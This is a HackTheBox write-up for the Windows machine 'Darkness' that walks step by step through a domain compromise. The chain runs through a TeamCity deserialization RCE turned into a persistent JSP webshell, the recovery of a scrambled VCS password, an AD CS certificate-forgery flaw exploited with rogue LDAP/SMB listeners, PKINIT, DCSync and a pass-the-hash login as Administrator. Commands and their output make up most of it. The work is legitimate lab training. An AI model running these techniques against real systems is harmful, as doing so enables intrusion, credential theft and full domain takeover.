---
title: "Darkness HackTheBox with Certighost"
date: 2026-12-27 19:30:00 +0530
tags: [WriteUp, Darkness, HTB, Enumeration, Active Directory, TeamCity, CVE-2026-63077, CVE-2026-54121, Certighost, ADCS, PKINIT, DCSync, WinRM, Password Decryption, Privilege Escalation, Windows]
categories: [WriteUps, HackTheBox]
image:
  path: /assets/images/Darkness_HTB/preview_darkness.png
---
# Darkness HackTheBox

`Darkness` is an easy-difficulty Windows machine that starts with a static marketing site on IIS. The interesting part is not on the main site at all, though. IIS is reverse-proxying a hidden TeamCity instance behind a host header, and that TeamCity build is vulnerable to CVE-2026-63077, an unauthenticated RCE through the agent polling protocol.

From there, the chain goes through a scrambled TeamCity VCS password, a low-privileged domain user, and then CVE-2026-54121, also known as **Certighost**. The AD CS bug lets a normal domain user get a certificate for `DC01$`, which is enough to PKINIT as the domain controller and DCSync the Administrator hash.

**Attack path:** Hidden DNS record → TeamCity RCE → scrambled VCS password → `l.dustiness` → Certighost → `DC01$` certificate → PKINIT → DCSync → Administrator.

![Darkness HackTheBox](/assets/images/Darkness_HTB/preview_darkness.png)

## Recon

### Nmap

I started with a full TCP scan and default scripts against the target.

```bash
nmap -sC -sV -p- --min-rate 5000 -T4 -oN nmap/darkness 10.129.7.18
```

The scan returned the classic domain controller footprint: DNS on 53, HTTP on 80, Kerberos on 88, RPC on 135, SMB on 139/445, LDAP on 389/636, Global Catalog on 3268/3269, WinRM on 5985, and AD Web Services on 9389. There were also the usual dynamic RPC ports.

The domain is `DARKNESS.HTB` and the domain controller is `DC01`. The clock was almost 8 hours ahead of my machine, so I synced the time before doing anything Kerberos-related.

```bash
sudo ntpdate 10.129.7.18
```

I added the basic entries to `/etc/hosts`.

```text
10.129.7.18 darkness.htb DC01.darkness.htb dc01
```

SMB signing was enabled and required. Null SMB and LDAP authentication were both allowed, but normal share and directory enumeration was denied. I ran `kerbrute` against a username list as well, which confirmed that `l.dustiness` was a valid domain user, but I did not have a password for that account yet.

### The hidden DNS record

Since anonymous LDAP was allowed, I checked the DNS zones directly instead of only looking at the main domain partition.

```bash
ldapsearch -x -H ldap://10.129.7.18 \
  -b "DC=DomainDnsZones,DC=DARKNESS,DC=HTB" \
  -s sub "(objectClass=dnsNode)" name dnsRecord
```

Among the normal `_ldap`, `_gc`, `_kerberos` and `_msdcs` records, there was one host that did not belong to the marketing site.

```text
# devops-portal, DARKNESS.HTB, MicrosoftDNS, DomainDnsZones.DARKNESS.HTB
dn: DC=devops-portal,DC=DARKNESS.HTB,CN=MicrosoftDNS,DC=DomainDnsZones,DC=DARKNESS,DC=HTB
name: devops-portal
dnsRecord:: BAABAAXwAACyAAAAAAAOEAAAAAAAAAAAfwAAAQ==
```

So there is a hidden `devops-portal.darkness.htb` record pointing to the domain controller. I added it to `/etc/hosts` as well.

```text
10.129.7.18 devops-portal.darkness.htb devops-portal
```

### TeamCity behind IIS ARR

Browsing to `http://devops-portal.darkness.htb/` showed a TeamCity login page. The responses also carried `X-Powered-By: ARR/3.0`, which confirmed IIS Application Request Routing was sitting in front of TeamCity. The TeamCity process itself was listening on localhost.

A quick version check confirmed the build.

```bash
curl -s http://devops-portal.darkness.htb/app/rest/server/version
```

```text
TeamCity 2026.1.2 (build 222647)
```

That version is vulnerable to CVE-2026-63077.

## Foothold: CVE-2026-63077

CVE-2026-63077 is an unauthenticated RCE in TeamCity's agent polling protocol. The short version is that an unauthenticated client can register a fake agent with `/app/agents/v1/register`, receive an agent session, and then send an XML command to `/app/agents/v1/commands/error`. That XML gets deserialized with XStream, and the gadget chain used by the public Rapid7 PoC abuses HSQLDB, DBCP, FreeMarker and Commons Collections to write a `.jspws` file into TeamCity's webroot. Requesting that JSP then runs the command with the privileges of the TeamCity service account.

I used the public Rapid7 proof of concept. The original JSP deletes itself after executing one command, so I modified the JSP slightly to stay on disk and read a `?c=` query parameter. That gave me a persistent command shell instead of a one-shot execution.

```bash
python3 webshell.py http://devops-portal.darkness.htb
```

```text
[+] Registering session: /app/agents/v1/register returned session ...
[+] Triggering deserialization: /app/agents/v1/commands/error returned HTTP 500
[+] Triggering JSPWS payload: /c153a74d8627.jspws returned HTTP 200
```

The dropped JSP accepts a command through `c`.

```bash
curl -s --get --data-urlencode "c=whoami" \
  http://devops-portal.darkness.htb/c153a74d8627.jspws
```

The response includes some HSQLDB output before the command output, but the result is clear:

```text
darkness\svc_teamcity
```

The JSP runs `cmd.exe /c <command>`, so commands like `whoami`, `dir`, `type` and `reg query` work fine. For anything with quotes or redirections, it is easier to use PowerShell encoded commands.

## Enumeration as svc_teamcity

First, let's see what the service account can do locally.

```cmd
whoami /all
whoami /priv
```

`svc_teamcity` is a normal domain user with a medium integrity token. It is not a local administrator. The token has `SeMachineAccountPrivilege` disabled, `SeChangeNotifyPrivilege` and `SeIncreaseWorkingSetPrivilege`, which is not very useful on its own. The account is in `Domain Users`, `Remote Management Users` is not present for this account, and most of its group membership is standard.

TeamCity itself is installed in `C:\TeamCity` and stores its data in:

```text
C:\ProgramData\JetBrains\TeamCity
```

The service was stopped as a Windows service, but a scheduled task named `\TeamCity` starts it at logon as `svc_teamcity`:

```text
cmd.exe /c C:\TeamCity\bin\start-teamcity.cmd
```

`C:\TeamCity\start_teamcity.ps1` was writable by `svc_teamcity`, but since the task runs as the same user, overwriting it does not give us any privilege escalation.

### TeamCity superuser token and REST API

The TeamCity logs are readable by `svc_teamcity`. In `logs\teamcity-server.log`, there was a current superuser authentication token. That token can be used against the TeamCity REST API using HTTP Basic auth with an empty username and the token as the password.

```bash
TOKEN='<SUPERUSER_TOKEN>'
```

```bash
curl -s -u ":$TOKEN" http://devops-portal.darkness.htb/app/rest/users
```

The `l.dustiness` account is a TeamCity `SYSTEM_ADMIN`. The other users are `m.ashford`, `a.fontaine`, `c.fortuna` and `k.sato`, but none of them had interesting global roles.

Next, the VCS roots.

```bash
curl -s -u ":$TOKEN" http://devops-portal.darkness.htb/app/rest/vcs-roots
```

```xml
<vcs-roots count="1">
  <vcs-root id="PlatformEngineering_InfraScripts" name="Infrastructure Deploy Scripts"
            href="/app/rest/vcs-roots/id:PlatformEngineering_InfraScripts"/>
</vcs-roots>
```

Looking at the VCS root details showed a Git repository on the domain controller, using `DARKNESS\l.dustiness` for authentication.

```bash
curl -s -u ":$TOKEN" \
  http://devops-portal.darkness.htb/app/rest/vcs-roots/id:PlatformEngineering_InfraScripts
```

```xml
<properties count="6">
  <property name="authMethod" value="PASSWORD"/>
  <property name="branch" value="refs/heads/main"/>
  <property name="secure:password"/>
  <property name="url" value="https://dc01.darkness.htb/platform/infra-scripts.git"/>
  <property name="userForTags" value="DARKNESS\l.dustiness"/>
  <property name="username" value="DARKNESS\l.dustiness"/>
</properties>
```

The REST API hides the value of `secure:password`, which is expected. The scrambled value is stored in TeamCity's HSQLDB data file:

```text
C:\ProgramData\JetBrains\TeamCity\system\buildserver.data
```

I copied that file into TeamCity's webroot through the JSP shell, downloaded it, and searched it for the TeamCity password prefix `zxx`.

```bash
strings buildserver.data | grep -oE 'zxx[0-9a-f]+' | sort -u
```

```text
zxx52eaeefe21fee6514a13c8559d3e28f2
```

TeamCity's `secure:` values are not really encrypted with a secret key. They are scrambled with 3DES using a static key that ships with TeamCity itself, so anyone who can read the value can reverse it. There are several public unscrambler scripts for this. Running the value through one of them gives the plaintext password.

```bash
python3 unscrambler.py zxx52eaeefe21fee6514a13c8559d3e28f2
```

```text
k7m3np9qx2vw
```

So the domain credentials are:

```text
DARKNESS\l.dustiness:k7m3np9qx2vw
```

## Shell as l.dustiness

Testing the credentials over SMB and WinRM confirmed the account is in `Remote Management Users`.

```bash
nxc smb 10.129.7.18 -u 'l.dustiness' -p 'k7m3np9qx2vw'
nxc winrm 10.129.7.18 -u 'l.dustiness' -p 'k7m3np9qx2vw' \
  -x 'type C:\Users\l.dustiness\Desktop\user.txt'
```

```text
WINRM  10.129.7.18  5985  DC01  [+] DARKNESS.HTB\l.dustiness:k7m3np9qx2vw (Pwn3d!)
```

That gave me `user.txt` from Lauren Dustiness's desktop. `l.dustiness` is still only a low-privileged domain user and not a local administrator on DC01, so the next step is privilege escalation.

## Privilege Escalation

### Standard AD enumeration

I collected BloodHound data and checked for ACL paths from `l.dustiness` and `svc_teamcity`. There was nothing useful. The account is only a member of `Domain Users` and `Remote Management Users`, and all the interesting ACEs belong to Domain Admins, Enterprise Admins or Administrators.

I also ran Certipy against the CA.

```bash
certipy find -u 'l.dustiness@darkness.htb' -p 'k7m3np9qx2vw' \
  -dc-ip 10.129.7.18 -vulnerable -stdout
```

The CA is `DARKNESS-CA`, web enrollment is disabled, and there are 11 enabled certificate templates. None of the standard ESC checks flagged anything.

The interesting template was `Machine`. It is enabled, schema version 1, allows enrollment for `Domain Computers`, and requires the SAN to be built from Active Directory rather than supplied in the request:

```text
Certificate Name Flag : SubjectAltRequireDns
                        SubjectRequireDnsAsCn
Enrollment Rights     : DARKNESS.HTB\Domain Admins
                        DARKNESS.HTB\Domain Computers
                        DARKNESS.HTB\Enterprise Admins
```

The `User` template is also schema version 1 and allows `Domain Users` to enroll, but trying ESC15 EKU injection against it did not work. The CA ignored the requested application policy and returned a normal certificate. The intended path here is not a normal ESC at all. It is **CVE-2026-54121, Certighost**.

### CVE-2026-54121 (Certighost)

Certighost abuses the way the CA builds the subject identity for templates that require a DNS SAN from Active Directory. When a certificate request is submitted for a template like `Machine`, the CA needs to look up the requesting computer account to build the SAN. The request can include custom `cdc` and `rmd` attributes. The `cdc` attribute tells the CA which host to contact, and the `rmd` attribute tells it which directory identity to resolve.

Instead of letting the CA talk to the real domain controller, we point `cdc` at our own machine and start two fake services:

- A rogue LDAP server on port 389, which answers the CA's directory lookups.
- A rogue SMB/LSA server on port 445, which handles the Netlogon machine-account authentication the CA performs.

The rogue SMB service validates the machine account against the real DC over Netlogon, so the authentication succeeds. The rogue LDAP service then answers the CA's lookup with the identity of the target domain controller instead of our fake computer. In this case, the target is `DC01$`, and the CA issues a certificate whose SAN is `DC01.DARKNESS.HTB` and whose security extension contains the SID of `DC01$`.

The public MORRIGAN-ADCS tool implements the full chain, including the computer account creation, rogue listeners, certificate request, and PKINIT.

```bash
git clone https://github.com/araizcorp/MORRIGAN-ADCS.git
cd MORRIGAN-ADCS
```

Because the rogue services need to bind ports 389 and 445, the tool has to run as root. I checked dependencies, callback reachability and port availability first.

```bash
python3 morrigan_adcs.py --check \
  -d darkness.htb -u l.dustiness \
  --dc-ip 10.129.7.18 --listener 10.10.15.49
```

A dry run validates the AD CS setup without creating a computer account or requesting a certificate.

```bash
python3 morrigan_adcs.py \
  -d darkness.htb -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip 10.129.7.18 --listener 10.10.15.49 \
  --dry-run --yes
```

Then the full run:

```bash
python3 morrigan_adcs.py \
  -d darkness.htb -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip 10.129.7.18 --listener 10.10.15.49 \
  --yes --show-secrets --debug \
  --output-dir morrigan-evidence
```

The debug output shows the whole chain in action.

```text
[*] Creating computer: GHOSTGYCWVEQA$
[*] Starting rogue servers (LSA:445 + LDAP:389)
[*] Requesting certificate (template=Machine, cdc=10.10.15.49)
[DEBUG] Rogue SMB NetLogon: validating DARKNESS\DC01$ (ParameterControl=0x820)
[DEBUG] Rogue SMB NetLogon: validation returned NTSTATUS 0x00000000 (STATUS_SUCCESS)
[DEBUG] Netlogon: validating DARKNESS\DC01$ (ParameterControl=0x820)
[DEBUG] Netlogon: validation returned NTSTATUS 0x00000000 (STATUS_SUCCESS)
[DEBUG] CA RPC: request_id=12, disposition=3 (CR_DISP_ISSUED)
    Saved: morrigan-evidence/dc01.pfx
```

Creating the computer account through LDAPS first failed with `WILL_NOT_PERFORM`, so the tool fell back to SAMR and succeeded. The important part is the CA response: `CR_DISP_ISSUED`, and the saved certificate is `dc01.pfx`.

### Clock skew and PKINIT as DC01$

In my run, the tool's final PKINIT step failed with `KRB_AP_ERR_SKEW`. The certificate had already been issued and saved, so the only problem was the time. `systemd-timesyncd` on my machine kept pulling the clock back after I set it.

If `ntpdate` works cleanly on your machine, the PKINIT step inside the tool should complete. For my run, I pulled the current time from LDAP and wrapped `certipy auth` with `faketime`, forcing `TZ=UTC` so the timestamp was not interpreted in my local timezone.

```bash
DC_STR=$(ldapsearch -x -H ldap://10.129.7.18 -s base -b '' currentTime \
  | awk '/currentTime:/ {print $2}' \
  | sed -E 's/^([0-9]{4})([0-9]{2})([0-9]{2})([0-9]{2})([0-9]{2})([0-9]{2}).*/\1-\2-\3 \4:\5:\6/')

TZ=UTC faketime -f "$DC_STR" certipy auth \
  -pfx morrigan-evidence/dc01.pfx \
  -dc-ip 10.129.7.18 -domain darkness.htb
```

```text
[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC01.DARKNESS.HTB'
[*]     Security Extension SID: 'S-1-5-21-1152179935-589108180-1989892463-1000'
[*] Using principal: 'dc01$@darkness.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
[*] Got hash for 'dc01$@darkness.htb': aad3b435b51404eeaad3b435b51404ee:<DC01_NT_HASH>
```

The certificate works for PKINIT as `DC01$`, and the KDC returns both a TGT and the NT hash of the machine account.

### DCSync as DC01$

`DC01$` is the domain controller's computer account, so it has the replication rights needed for DCSync. Using the recovered NT hash, I dumped the Administrator account.

```bash
secretsdump.py -hashes ':<DC01_NT_HASH>' -just-dc-user Administrator \
  -dc-ip 10.129.7.18 'DARKNESS/DC01$@10.129.7.18'
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>:::
[*] Kerberos keys grabbed
...
```

That gave me the Administrator NT hash and Kerberos keys for the domain.

### Root

Finally, I used WinRM with pass-the-hash as Administrator and read `root.txt` from the Administrator desktop.

```bash
nxc winrm 10.129.7.18 -u Administrator -H '<ADMIN_NT_HASH>' \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

```text
WINRM  10.129.7.18  5985  DC01  [+] DARKNESS.HTB\Administrator:<ADMIN_NT_HASH> (Pwn3d!)
WINRM  10.129.7.18  5985  DC01  [+] Executed command (shell type: cmd)
```

With pass-the-hash, `nxc winrm` used a `cmd` shell, so `type` was needed instead of PowerShell's `Get-Content`. Both `user.txt` and `root.txt` were retrieved. Since the box is still active, I am leaving the flag values out of this writeup.

## Key takeaways

- A hidden DNS record plus an IIS reverse proxy can expose internal tooling that is not reachable from the main site.
- TeamCity's `secure:` values are only obfuscated. If an attacker can read the HSQLDB data file, VCS and deploy credentials are recoverable.
- CVE-2026-54121 shows why AD CS attack surface goes beyond standard ESC checks. A CA that follows attacker-controlled `cdc` and `rmd` attributes during certificate enrollment can be tricked into issuing a certificate for a domain controller machine account.

Rooted!
